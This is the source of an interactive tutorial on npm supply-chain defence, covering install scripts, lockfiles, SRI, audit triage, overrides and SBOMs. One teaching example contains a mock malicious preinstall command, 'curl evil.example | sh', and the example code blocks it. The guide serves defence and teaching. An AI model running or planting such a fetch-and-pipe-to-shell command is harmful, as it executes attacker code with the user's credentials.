(() => {
  // Small drawing helpers for this file's pictures. They are drawn 360 wide, so they fit on a phone.
  const T = (x, y, s, c = 'd-text d-mid') => `<text class="${c}" x="${x}" y="${y}">${s}</text>`;
  const B = (x, y, w, h, c, ...lines) => `<rect class="${c}" x="${x}" y="${y}" width="${w}" height="${h}" rx="8"/>` +
    lines.map((l, i) => T(x + w / 2, y + h / 2 + 5 + (i - (lines.length - 1) / 2) * 18, l, (i ? 'd-dim d-small' : 'd-bold') + ' d-mid')).join('');
  const A = d => `<path class="d-arrow" d="${d}"/>`;
  const L = d => `<path class="d-line" d="${d}"/>`;

  const frames = list => list.map(([caption, svg]) => `<g class="step-frame" data-caption="${caption.replace(/"/g, '&quot;')}">${svg}</g>`).join('');

  registerGuide('supply-chain-third-party-sri', {
    schema: 3,
    id: 'supply-chain-third-party-sri',
    track: 'security',
    order: 7,
    level: 'Hard',
    title: 'Supply-chain and third-party script risk: SRI, lockfiles, npm audit and sandboxing',
    concepts: ['security', 'devops', 'npm', 'iframe'],
    verified: '2026-12-29',
    goal: 'After this guide you can name where third-party code gets into your project, and put something small and effective in the way at each of these places.',
    ask: ['How many packages does the project have, with everything they bring along?', 'Who may publish?', 'Which untrusted scripts are on the page?', 'Is there a page with a password or a card?'],
    plain: 'You install a small package that formats dates. It brings along 30 others. One of their 40 authors has their password stolen on a Tuesday night. The thief publishes a new version, one that looks quite normal, with one line more: when **installing**, it copies all passwords from the computer. On Wednesday morning the pipeline runs `npm install`. Nobody has opened a browser, nobody has made a mistake, and yet the keys are gone.',
    start: {
      know: 'You know what npm and `package.json` are, and that you can load scripts from other servers.',
      need: 'Follow the path of third-party code like a parcel: from the author to npm, to your computer, into your files, to the visitor. At **each** station you can put one small thing in the way. None is perfect. But five together stop nearly everything.'
    },
    words: [
      ['Supply chain', 'Everything from outside that your product rests on, and its path to you.'], ['Dependency', 'A package that yours needs, or that one of these needs.'], ['Install script', 'A command that a package runs when being installed.'], ['Lockfile', 'Writes down exactly which version, with which content, was installed.'], ['Fingerprint', 'A hash of the content. If one byte changes, it is a different one.'], ['npm ci', 'Installs exactly what is in the lockfile.'], ['Waiting period', 'Only take versions that are some days old.'], ['Typosquatting', 'A malicious package with nearly the right name.'], ['SRI', 'A fingerprint on a `<script>` tag.'], ['npm audit', 'Compares your packages with known gaps.'],
      ['SBOM', 'A list of ingredients: every package in your product, with its version.'],
      ['overrides', 'A rule in `package.json` that forces a version deep in the tree.'],
      ['Licence', 'Says what you may do with third-party code.']
    ],
    big: [
      { figure: 'chain' },
      { ordered: ['Fewer packages.', 'Nothing runs when installing.', 'The lockfile, and waiting.', 'Read each change to it, by program.', 'Untrusted scripts on the page.', 'Sort the warnings.'] }
    ],
    lesson: [
      {
        title: 'Fewer packages',
        body: [
          { word: ['Supply chain', 'The chain is as long as the number of people whom you trust. And you trust not only those whom you know.'] },
          { word: ['Dependency', 'Each package may bring along others, and these again others:'] },
          { play: { id: 'count', title: 'Try it: how many are there really?', js: "const needs = {\n  shop: ['react', 'dates', 'charts'], react: [], dates: ['pad', 'names'], pad: [], names: ['pad', 'text'],\n  text: ['tiny'], tiny: [], charts: ['colours', 'text', 'maths'], colours: ['text'], maths: ['tiny'],\n};\nfunction all(name, seen = new Set()) {\n  for (const n of needs[name]) if (!seen.has(n)) { seen.add(n); all(n, seen); }\n  return seen;\n}\nconsole.log('written in package.json:', needs.shop.length);\nconsole.log('really installed:', all('shop').size, [...all('shop')]);\nneeds.shop = ['react', 'charts'];\nconsole.log('without dates:', all('shop').size);", task: 'A real project often has 20 written down and 800 installed. What does this mean for "we check each package"?' } },
          'So ask first: does the browser not already do this? For dates there is `Intl`, for copying `structuredClone`, for requests `fetch`. Ten lines of your own are often better than one more package.',
          { think: { q: 'When is a package the better choice?', a: 'If it is difficult and many people check it: encryption, time zones, cleaning HTML. There your own ten lines are the greater risk.' } }
        ]
      },
      {
        title: 'Nothing runs when installing',
        body: [
          { word: ['Install script', 'A package may name a command that runs directly after downloading (`postinstall`). It has the same rights as you: it can read your files and the keys of the pipeline.'] },
          'So third-party code first runs when **installing**, long before the browser. Hardly any package needs this. Switch it off:',
          { code: { label: '.npmrc', lang: 'ini', src: "ignore-scripts=true\nmin-release-age=7" } },
          { play: { id: 'scripts', title: 'Try it: who wants to run something?', js: "const packages = [\n  { name: 'react', scripts: {} }, { name: 'pad', scripts: { test: 'node t.js' } },\n  { name: 'image-tool', scripts: { postinstall: 'node build.js' } }, { name: 'dates-2', scripts: { preinstall: 'curl evil.example | sh' } },\n];\nconst RUNS = ['preinstall', 'install', 'postinstall'], allowed = ['image-tool'];\nfor (const p of packages) {\n  const own = RUNS.filter(s => p.scripts[s]);\n  if (own.length) console.log(p.name.padEnd(11), allowed.includes(p.name) ? 'allowed, on the list' : 'BLOCKED: ' + p.scripts[own[0]]);\n}", task: 'Why does `test` not count among the dangerous ones?' } },
          'For the few that really need it (they compile something, for example), there is a short list of exceptions. Newer versions of npm have this switched off by themselves.',
          'And in the pipeline two separate steps: **building** without keys, and **publishing** with keys but without third-party code.',
          { think: { q: 'Install scripts are off. Is a malicious package now harmless?', a: 'No. It runs as soon as you import it: in the tests, when building, in the browser. But the most frequent and quickest way is closed.' } }
        ]
      },
      {
        title: 'The lockfile, and waiting',
        body: [
          '`package.json` says: "dates, version 2.1 **or newer**". So today and tomorrow you may get something different.',
          { word: ['Lockfile', '`package-lock.json` holds down: exactly 2.1.4, from this address, with this fingerprint. For all 800.'] },
          { word: ['Fingerprint', 'This is a hash of the content. If a single byte is different, the fingerprint no longer fits, and npm refuses.'] },
          { word: ['npm ci', 'It installs exactly that, or nothing. `npm install` on the other hand may take newer ones. So in the pipeline always `npm ci`.'] },
          { word: ['Waiting period', 'Most malicious versions are discovered **within hours or a few days**. If you only take versions that are at least seven days old, others discover them for you.'] },
          { stepper: 'wait' },
          { play: { id: 'choose', title: 'Try it: which version is taken?', js: "const versions = [{ v: '2.1.3', age: 60 }, { v: '2.1.4', age: 12 }, { v: '2.1.5', age: 0.3 }];\nconst choose = (list, minAge) => list.filter(x => x.age >= minAge).at(-1).v;\nconsole.log('newest:           ', choose(versions, 0));\nconsole.log('at least 7 days:  ', choose(versions, 7));\nconsole.log('from the lockfile:', '2.1.3', '(until someone updates it deliberately)');", task: 'An urgent security update is only one day old. How do you proceed?' } },
          'The lockfile says "it is **the same** thing". It does not say "it is **good**".',
          { think: { q: 'Which command should therefore never be in a Dockerfile?', a: '`npm install`. And `npx something` without a version either: this always fetches the newest one and runs it at once.' } }
        ]
      },
      {
        title: 'Read each change, by program',
        body: [
          'In the pull request it says: `package-lock.json +1,204 −380`. Everybody scrolls past. That is exactly where one hides something.',
          { word: ['Typosquatting', 'For example `reacct` instead of `react`: a typing mistake, or a name suggested by an AI that someone has quickly registered.'] },
          'So a small program reads the change and only says what is **unusual**:',
          { play: { id: 'review', title: 'Try it: what is unusual?', js: "const known = ['react', 'dates', 'charts'];\nfunction distance(a, b) {                                             // how many letters differ\n  const d = Array.from({ length: a.length + 1 }, (_, i) => [i, ...Array(b.length).fill(0)]);\n  for (let j = 0; j <= b.length; j++) d[0][j] = j;\n  for (let i = 1; i <= a.length; i++) for (let j = 1; j <= b.length; j++)\n    d[i][j] = Math.min(d[i - 1][j] + 1, d[i][j - 1] + 1, d[i - 1][j - 1] + (a[i - 1] !== b[j - 1]));\n  return d[a.length][b.length];\n}\nconst before = { react: { version: '19.2.0', hash: 'aa' }, dates: { version: '2.1.3', hash: 'bb' } };\nconst after = { react: { version: '19.2.0', hash: 'zz' }, dates: { version: '2.1.4', hash: 'cc', script: true }, reacct: { version: '1.0.0', hash: 'dd' } };\nfor (const [name, p] of Object.entries(after)) {\n  const old = before[name], why = [];\n  if (!old) why.push('new');\n  const like = known.find(k => k !== name && distance(k, name) === 1);\n  if (like) why.push('looks like ' + like);\n  if (old && old.version === p.version && old.hash !== p.hash) why.push('same version, other content!');\n  if (p.script && !old?.script) why.push('suddenly wants to run a script');\n  if (why.length) console.log(name + ':', why.join(', '));\n}", task: 'Which of the three messages is the most alarming, and why?' } },
          'If there is nothing unusual, it says nothing. Only then is it still read in half a year.',
          { think: { q: 'Someone updates one package, and the program reports eleven new ones. What do you do?', a: 'Ask whether that is necessary. A package that suddenly brings eleven others along has changed. Perhaps the old version is enough, or another package.' } }
        ]
      },
      {
        title: 'Untrusted scripts on the page',
        body: [
          'Some code does not come through npm at all, but with a `<script src="https://other.example/x.js">`. The maker can exchange it at any time, and with it what runs on **your** page.',
          { word: ['SRI', 'With `integrity` you write the fingerprint on the tag. If the content is a different one, the browser refuses the script:'] },
          { code: { label: 'html', lang: 'html', src: "<script src=\"https://cdn.example/chart-4.2.0.js\"\n        integrity=\"sha384-9kF…\" crossorigin=\"anonymous\"></script>" } },
          { play: { id: 'sri', title: 'Try it: one letter is enough', js: "// a toy hash for looking at. The real one is SHA-384\nconst hash = t => { let h = 7; for (const c of t) h = Math.imul(h ^ c.charCodeAt(0), 16777619) ^ (h >>> 13); return (h >>> 0).toString(16); };\nconst good = 'draw(chart)', integrity = hash(good);\nconst browser = content => hash(content) === integrity ? 'runs' : 'refused, content has changed';\nconsole.log('same file:     ', browser('draw(chart)'));\nconsole.log('one more line: ', browser('draw(chart);steal()'));\nconsole.log('honest update: ', browser('draw(chart, colour)'));", task: 'The third line is no attack. For which scripts is SRI therefore unsuitable?' } },
          { table: { title: 'What for which script?', head: ['Script', 'What to do'], rows: [
            ['a fixed version of a library', 'copy it to your own server, or SRI'],
            ['changes all the time (tag manager, chat)', 'SRI is not possible: keep it away from sensitive pages'],
            ['on a page with a password or a card', 'none at all'],
            ['a partner with a surface of its own', 'an iframe on another domain']
          ] } },
          { demo: 0 },
          { think: { q: 'An untrusted script is on the page and turns malicious. What is the last wall?', a: 'The CSP with `connect-src`: it says where data may be **sent**. The script can then read, but has a hard time getting it out.' } }
        ]
      },
      {
        title: 'Sort the warnings',
        body: [
          { word: ['npm audit', 'It compares your 800 packages with a list of known gaps. The result: "47 vulnerabilities, 3 critical". Where to begin?'] },
          'First by **place**: does this package reach the visitor at all?',
          { play: { id: 'audit', title: 'Try it: sort', js: "const found = [\n  { name: 'test-runner', level: 'critical', place: 'build' }, { name: 'markdown', level: 'high', place: 'browser' },\n  { name: 'web-server', level: 'critical', place: 'server' }, { name: 'lint-rule', level: 'high', place: 'build' },\n  { name: 'pad', level: 'low', place: 'browser' },\n];\nconst P = { browser: 3, server: 3, build: 1 }, L = { critical: 3, high: 2, low: 1 };\nfor (const f of found.toSorted((a, b) => P[b.place] * L[b.level] - P[a.place] * L[a.level]))\n  console.log(String(P[f.place] * L[f.level]).padStart(2), f.name.padEnd(12), f.level.padEnd(9), f.place);", task: 'The critical gap in the test program comes only in third place. When would it still be urgent?' } },
          'Whatever is not repaired gets a **reason and a date**: "only when building, look again on 1 March". So the list is normally empty, and a new entry attracts attention.',
          'And leave `npm audit fix --force` alone: it installs new main versions without anybody testing.',
          { demo: 1 },
          { think: { q: 'How many malicious packages does `npm audit` find on their first day?', a: 'Practically none. It knows only what has already been reported. Against new ones, waiting and the switched-off install scripts help.' } }
        ]
      },
      {
        title: 'Repair something that is not yours',
        body: [
          'The warning is about `tiny-parser 1.2.0`. You have never installed it. It came with `big-tool`, which came with `chart-lib`. And `chart-lib` has not published anything new for a year. What do you do?',
          'First ask **who** needs it: `npm ls tiny-parser` (or `npm explain`). It shows the way from your project to it.',
          { word: ['overrides', 'An entry in `package.json`: "Wherever this package is needed, take **this** version." In Yarn it is called `resolutions`, in pnpm it is under `overrides` as well.'] },
          { code: { label: 'package.json', lang: 'json', src: "{\n  \"overrides\": {\n    \"tiny-parser\": \"1.2.1\",\n    \"big-tool\": { \"left-thing\": \"2.0.3\" }\n  }\n}", notes: ['The first line applies everywhere. The second one only below `big-tool`.'] } },
          { table: { title: 'Four steps, in this order', head: ['Step', 'When does it help?'], rows: [
            ['1. update normally: `npm update chart-lib`', 'the package in between already allows the repaired version. **Often this is enough.**'],
            ['2. `overrides` to the next small version (1.2.0 to 1.2.1)', 'nobody in between has updated'],
            ['3. `overrides` to a new main version (1 to 2)', 'risky: `big-tool` was never tested with it. Only with your own tests.'],
            ['4. exchange `chart-lib`', 'nobody looks after it any more']
          ] } },
          { callout: { kind: 'warn', title: 'An override is a debt', paras: ['It stays, even when it is no longer needed, and then it holds an **old** version. Write a comment with a date next to it, and delete it as soon as step 1 works.'] } },
          { think: { q: 'You have set an override, but `npm ls` still shows the old version. Why?', a: 'The lockfile still holds the old one. Run `npm install` again and look at the change in the lockfile. Sometimes the entry in `node_modules` has to be deleted as well.' } }
        ]
      },
      {
        title: 'A list of ingredients: SBOM and licences',
        body: [
          'One evening the news says: "Serious gap in `log-thing`, all versions below 2.17." Your company has 40 applications. Which ones are affected? Without preparation, 40 teams now begin to search.',
          { word: ['SBOM', 'Software Bill of Materials. A file with all packages in a product: name, version, fingerprint, licence. It is made at each release and kept.'] },
          { code: { label: 'make one', lang: 'bash', src: 'npm sbom --sbom-format cyclonedx > sbom.json', notes: ['The two usual formats are CycloneDX and SPDX. Programs can read both.'] } },
          'Then the question is answered in seconds: search 40 files for one name. Some customers and authorities demand such a file. In the EU, the Cyber Resilience Act will make it a duty for many products from December 2027 on.',
          { play: { id: 'sbom', title: 'Try it: who is affected?', task: 'Search for the licence `AGPL-3.0`. Which question would you ask the team?', js: "const sboms = {\n  shop:    [{ name: 'log-thing', version: '2.14.1', licence: 'MIT' }, { name: 'react', version: '19.2.0', licence: 'MIT' }],\n  admin:   [{ name: 'log-thing', version: '2.17.0', licence: 'MIT' }, { name: 'pdf-maker', version: '3.0.0', licence: 'AGPL-3.0' }],\n  website: [{ name: 'react', version: '19.2.0', licence: 'MIT' }],\n};\nconst older = (a, b) => { const x = a.split('.').map(Number), y = b.split('.').map(Number);\n  for (let i = 0; i < 3; i++) if (x[i] !== y[i]) return x[i] < y[i]; return false; };\nfor (const [app, list] of Object.entries(sboms)) {\n  const hit = list.find(p => p.name === 'log-thing' && older(p.version, '2.17.0'));\n  console.log(app.padEnd(8), hit ? 'AFFECTED: ' + hit.version : 'not affected');\n}" } },
          'And in this list there is a second thing that people like to forget:',
          { word: ['Licence', 'Third-party code belongs to someone. The licence says what you may do with it. No licence means: you may do **nothing**.'] },
          { table: { title: 'The usual licences', head: ['Licence', 'In short', 'In a closed product?'], rows: [
            ['MIT, BSD, ISC', 'do what you like, but keep the notice', 'yes'],
            ['Apache 2.0', 'the same, with rules about patents', 'yes'],
            ['MPL', 'publish your changes to **their** files', 'yes, with care'],
            ['GPL, AGPL', 'anyone who passes it on must also open up their **own** code. AGPL: even if it only runs as a service.', 'ask the lawyers first'],
            ['none', 'nothing is allowed', 'no']
          ] } },
          'A small program in the pipeline compares each new package with a list of allowed licences. This is easier than finding out after two years that the PDF library was AGPL.',
          'And "keep the notice" is meant seriously: the bundle that you deliver must contain the licence texts. Build tools can collect them in one file.',
          { think: { q: 'Does it matter for packages that are only used for building?', a: 'Mostly not. You do not pass them on. The licence matters for what gets into the product.' } }
        ]
      }
    ],
    deeper: [
      { title: 'If it has happened', body: [
        'First exchange the keys, then search. Everything that the pipeline or the computer could read counts as stolen: npm, cloud, GitHub. Then look in the lockfiles of all projects for the version.'
      ] },
      { title: 'Proof of origin', body: [
        'Some packages carry a signed proof: "built from this commit by this pipeline" (provenance). If a package has always had it and the new version does not, this is a very good reason for an alarm.'
      ] },
      { title: 'Internal names', body: [
        'If your company has packages of its own, give them a scope: `@company/buttons`, and fix in `.npmrc` where it comes from. Otherwise someone registers `buttons` publicly, and npm takes theirs.'
      ] },
      { title: 'Updating anyway', body: [
        'Waiting does not mean never updating. A robot opens a pull request each week, with versions that are old enough. Small steps are easier than one great leap after two years.'
      ] }
    ],
    walk: [
      'The program that reads the change to the lockfile in each pull request:',
      { code: { label: 'lock-review.js', lang: 'js', src: "export function review(before, after, { registry = 'https://registry.npmjs.org/', known = [] } = {}) {\n  const found = [];\n  for (const [path, p] of Object.entries(after.packages)) {\n    const old = before.packages[path];\n    if (!path || p.link) continue;                                               // our own project\n    if (old && old.integrity === p.integrity && old.resolved === p.resolved) continue;\n\n    const name = path.split('node_modules/').at(-1);\n    const say = why => found.push(`${name}@${p.version}: ${why}`);\n    if (!old) say('new');\n    const like = known.find(k => k !== name && nearly(k, name));\n    if (!old && like) say(`looks like ${like}`);\n    if (old?.version === p.version) say('same version, other content');\n    if (!p.integrity) say('no fingerprint');\n    if (!p.resolved?.startsWith(registry)) say(`comes from ${p.resolved}`);\n    if (p.hasInstallScript && !old?.hasInstallScript) say('wants to run a script');\n  }\n  return found;                                                                   // empty: say nothing\n}\n\nfunction nearly(a, b) {                                                           // one letter more, less, or different\n  if (Math.abs(a.length - b.length) > 1) return false;\n  let i = 0;\n  while (i < a.length && a[i] === b[i]) i++;\n  const rest = (x, y) => a.slice(i + x) === b.slice(i + y);\n  return rest(1, 1) || rest(1, 0) || rest(0, 1);\n}" } },
      'And the fingerprint for a script tag:',
      { code: { label: 'sri.js', lang: 'js', src: "import { createHash } from 'node:crypto';\n\nexport const integrity = content => 'sha384-' + createHash('sha384').update(content).digest('base64');\n\nexport function scriptTag(url, content) {\n  return `<script src=\"${url}\" integrity=\"${integrity(content)}\" crossorigin=\"anonymous\"></script>`;\n}" } },
      { lines: { title: 'What to notice', lang: 'js', rows: [
        ["old?.version === p.version", 'A published version never changes. If the content is a different one, stop at once.'],
        ['p.resolved?.startsWith(registry)', 'Someone could have entered another address in the lockfile.'],
        ['crossorigin="anonymous"', 'Without it the browser cannot check, and blocks the script.']
      ] } }
    ],
    mistakes: [
      { wrong: '`npm install` in the pipeline.', right: '`npm ci`.' },
      { wrong: 'Always the newest version on the first day.', right: 'Wait seven days, others discover the bad ones.' },
      { wrong: '"We have a lockfile, so we are safe."', right: 'It says "the same", not "good".' },
      { wrong: '`integrity` on a script that its maker keeps changing.', right: 'It breaks at the next update. Copy it or keep it away.' },
      { wrong: 'Keys in the same step in which third-party packages run.', right: 'Build without keys, publish without third-party code.' },
      { wrong: 'An `override` that nobody ever removes.', right: 'Write the date and the reason next to it. Later it holds back exactly the update that you need.' }
    ],
    say: [
      'I think along the path of the code: author, npm, our computers, our files, the browser. At each station I put something small in the way.',
      'The most dangerous moment is installing, because third-party code can run there beside our keys. So install scripts are off, and the build step has no keys. We install with `npm ci` and only take versions that are at least a week old.',
      'A lockfile guarantees that it is the same, not that it is good. So a program reads each change: new packages, similar names, new scripts, other sources.',
      'For scripts from other servers I use SRI if the file never changes. The others stay away from pages with a password or a card. I sort audit warnings first by place, then by severity.'
    ],
    follow: [
      ['Is it not dangerous to take security updates a week late?', 'For real, known gaps there is an exception by hand, with a second person. For everything else, the danger of a fresh malicious version is greater than that of a week of delay.'],
      ['Could one not put all packages into the repository?', 'It is possible, and then nothing changes unnoticed. But then nobody reads the changes of 100,000 lines either. The lockfile with fingerprints does the same with less.'],
      ['What about packages suggested by an AI?', 'Look each one up: does it exist, since when, who uses it? Invented names are registered by others on purpose. The program above reports each new name.'],
      ['Which measure first?', '`ignore-scripts=true` and `npm ci`. Two lines, one afternoon, and the two most frequent ways are closed.'],
      ['A gap is in a package deep down in the tree. What do you do?', '`npm explain` shows who needs it. First a normal update. If this is not possible, `overrides` to the next small version, with a note, and delete it later.'],
      ['What is an SBOM good for?', 'It lists all packages of each release. When a gap becomes known, I can say in seconds which products are affected.'],
      ['Which licences are a problem?', 'GPL and AGPL in a closed product, and packages without a licence. A check in the pipeline stops them early.']
    ],
    quiz: [
      ['When does third-party code run for the first time?', 'When installing, by an install script.'],
      ['What does the lockfile guarantee?', 'That it is the same content, not that it is good.'],
      ['Why wait seven days?', 'Most malicious versions are discovered by then.'],
      ['What does `integrity` do?', 'The browser refuses the script if its content is different.'],
      ['For which scripts is it unsuitable?', 'For those whose maker keeps changing them.'],
      ['By what do you sort audit warnings first?', 'By place: browser, server, or only when building.'],
      ['A package has no licence at all. May you use it?', 'No. Without a licence nothing is allowed.']
    ],
    takeaways: [
      'You trust more people than you know.',
      'It begins when installing.',
      'The same is not the same as good.',
      'Let others be the first.',
      'Five small walls.'
    ],
    figures: [
      {
        id: 'chain', viewBox: '0 0 360 190', title: 'The path, and what is in the way',
        desc: 'Author, npm, computer, bundle, visitor with walls.',
        caption: 'Above the stations, below what you put in the way there.',
        svg: `${[['author', 'f-grey', 'fewer', 'packages'], ['npm', 'f-grey', 'wait', '7 days'], ['build', 'f-yellow', 'no scripts', 'no keys'], ['files', 'f-blue', 'lockfile', 'review'], ['visitor', 'f-green', 'SRI', 'CSP']].map(([n, c, a, b], i) => B(4 + i * 72, 22, 62, 48, c, n) + (i ? `<path class="d-line" d="M${-5 + i * 72} 46 H${3 + i * 72}"/>` : '') + `<path class="d-line d-dash" d="M${35 + i * 72} 74 V112"/>` + T(35 + i * 72, 132, a, 'd-dim d-small d-mid') + T(35 + i * 72, 152, b, 'd-dim d-small d-mid')).join('')}`
      }
    ],
    steppers: [
      {
        id: 'wait', viewBox: '0 0 360 130', title: 'A malicious version, day by day',
        desc: 'Day 0 published, day 1 discovered, day 2 removed, day 7 you look.',
        svg: frames([[0, 'published', 'f-red', 'Day 0: the malicious version 2.1.5 appears. Anyone who always takes the newest has it now.'], [1, 'discovered', 'f-yellow', 'Day 1: someone notices strange requests and reports it.'], [2, 'removed', 'f-green', 'Day 2: npm removes the version.'], [7, 'you look', 'f-green', 'Day 7: you look for versions that are at least a week old. This one no longer exists.']].map(([d, s, c, t]) => [t, `<path class="d-line" d="M20 92 H340"/>${[0, 1, 2, 3, 4, 5, 6, 7].map(i => `<circle class="${i === d ? c : 'f-grey'}" cx="${36 + i * 41}" cy="92" r="${i === d ? 9 : 5}"/>` + T(36 + i * 41, 122, String(i), 'd-dim d-small d-mid')).join('')}${B(Math.min(236, Math.max(4, 36 + d * 41 - 55)), 16, 110, 44, c, s)}`]))
      }
    ],
    demos: [
      {
        title: 'Five walls',
        intro: 'Five attacks. Which walls stop which?',
        markup: `<div class="demo-controls"><label><input type="checkbox" class="fw" value="s"> no install scripts</label><label><input type="checkbox" class="fw" value="w"> wait 7 days, npm ci</label><label><input type="checkbox" class="fw" value="r"> review of the lockfile</label><label><input type="checkbox" class="fw" value="i"> SRI</label><label><input type="checkbox" class="fw" value="c"> CSP connect-src</label></div><div class="demo-stage"><ul class="fw-l"></ul></div><p class="demo-readout fw-r" aria-live="polite"></p>`,
        css: '',
        js(root, G) {
          const $ = s => root.querySelector(s); const Q = [['New version steals keys when installing', 's', 'w'], ['Package "reacct" instead of "react"', 'r'], ['Script on another server is exchanged', 'i', 'c'], ['Hidden change in the lockfile', 'r'], ['Package in the bundle sends entries away', 'w', 'c']];
          function draw() { const h = new Set([...root.querySelectorAll('.fw:checked')].map(x => x.value)); let n = 0; $('.fw-l').replaceChildren(...Q.map(([t, ...w]) => { const k = w.filter(x => h.has(x)).length; n += k > 0; const li = document.createElement('li'); li.textContent = t + ': ' + (k ? 'stopped' + (k > 1 ? ' twice' : '') : 'gets through'); return li; })); G.put($('.fw-r'), n + ' of 5 stopped with ' + h.size + (h.size === 1 ? ' wall.' : ' walls.')); }
          root.addEventListener('change', draw); draw();
        },
        read: 'Find the smallest number of walls that stops all five.'
      },
      {
        title: 'How urgent?',
        intro: 'A warning from npm audit. What do you do?',
        markup: `<div class="demo-stage"><b class="ur-q"></b></div><div class="demo-controls"><button type="button" data-a="2">Today</button><button type="button" data-a="1">In the next weekly update</button><button type="button" data-a="0">Postpone, with a reason and a date</button><button type="button" class="ur-n">Next</button></div><p class="demo-readout ur-r" aria-live="polite"></p>`,
        css: '',
        js(root, G) {
          const $ = s => root.querySelector(s), N = ['Postpone it.', 'Next update.', 'Today.']; const Q = [['Critical, in the program that signs people in on the server', 2, 'It is reachable from outside.'], ['High, in a tool that only counts lines when building', 0, 'It only sees your own files.'], ['Low, in the browser: a slow search pattern', 1, 'It concerns only the visitor themselves.'], ['Critical, in a test tool', 0, 'Unless it runs in the pipeline beside the keys. Check this.'], ['High, in the browser: Markdown lets scripts through', 2, 'If strangers write the texts, this is XSS.']]; let at = 0;
          const draw = () => { G.put($('.ur-q'), Q[at][0]); G.put($('.ur-r'), 'Warning ' + (at + 1) + ' of ' + Q.length); };
          for (const b of root.querySelectorAll('[data-a]')) b.addEventListener('click', () => { const [, a, w] = Q[at]; G.put($('.ur-r'), (+b.dataset.a === a ? 'Right. ' : N[a] + ' ') + w); });
          $('.ur-n').addEventListener('click', () => { at = (at + 1) % Q.length; draw(); }); draw();
        },
        read: 'Ask twice: does it reach someone from outside? And can that person influence it?'
      }
    ],
    prereqs: [['security-headers-csp', 'from where the page may load'], ['xss', 'what third-party code can do on the page']],
    related: ['security-headers-csp', 'xss', 'trusted-types-dom-sinks', 'mfe-partner-remote-checkout-sandbox', 'tame-third-party-scripts'],
    staff: [
      '"Do we have it?" has to take five minutes.',
      'Building without keys, publishing without third-party code.',
      'Update weekly, small and boring.',
      'Offer marketing a way, do not just forbid.'
    ],
    sources: [
      ['npm Docs: npm ci', 'https://docs.npmjs.com/cli/v11/commands/npm-ci'],
      ['npm Docs: config, min-release-age and ignore-scripts', 'https://docs.npmjs.com/cli/v11/using-npm/config'],
      ['GitHub Changelog: breaking changes for npm v12', 'https://github.blog/changelog/2026-06-09-upcoming-breaking-changes-for-npm-v12/'],
      ['InfoQ: npm 12 released', 'https://www.infoq.com/news/2026/08/npm-12-released/'],
      ['MDN: Subresource Integrity', 'https://developer.mozilla.org/en-US/docs/Web/Security/Subresource_Integrity'],
      ['OWASP: NPM Security', 'https://cheatsheetseries.owasp.org/cheatsheets/NPM_Security_Cheat_Sheet.html'],
      ['esbuild: Metafile', 'https://esbuild.github.io/api/#metafile']
    ],
    portal: {
      good: ['Third-party code runs for the first time **when installing**, beside your keys: `ignore-scripts=true`, `min-release-age=7`, and `npm ci` in the pipeline. The lockfile says "the same", not "good". So a small program reads each change: new package, similar name, same version with other content, new script, another source.', 'SRI (`integrity` and `crossorigin`) only for files that **never change**, otherwise copy them. No untrusted scripts on pages with a password or card, and `connect-src` as the last wall. Sort `npm audit` first by **place** (browser, server, build), then by severity. Build without keys, publish without third-party code.'],
      code: { lang: 'js', tags: ['npm', 'lockfile', 'supply chain', 'sri'], src: "// in each pull request: what does the change to package-lock.json bring in?\nexport function review(before, after, registry = 'https://registry.npmjs.org/') {\n  const found = [];\n  for (const [path, p] of Object.entries(after.packages)) {\n    const old = before.packages[path];\n    if (!path || p.link) continue;\n    if (old && old.integrity === p.integrity && old.resolved === p.resolved) continue;\n    const say = why => found.push(`${path}@${p.version}: ${why}`);\n    if (!old) say('new');\n    if (old?.version === p.version) say('same version, other content');\n    if (!p.integrity) say('no fingerprint');\n    if (!p.resolved?.startsWith(registry)) say(`comes from ${p.resolved}`);\n    if (p.hasInstallScript && !old?.hasInstallScript) say('wants to run a script');\n  }\n  return found;                                            // empty: say nothing\n}" }
    }
  });
})();
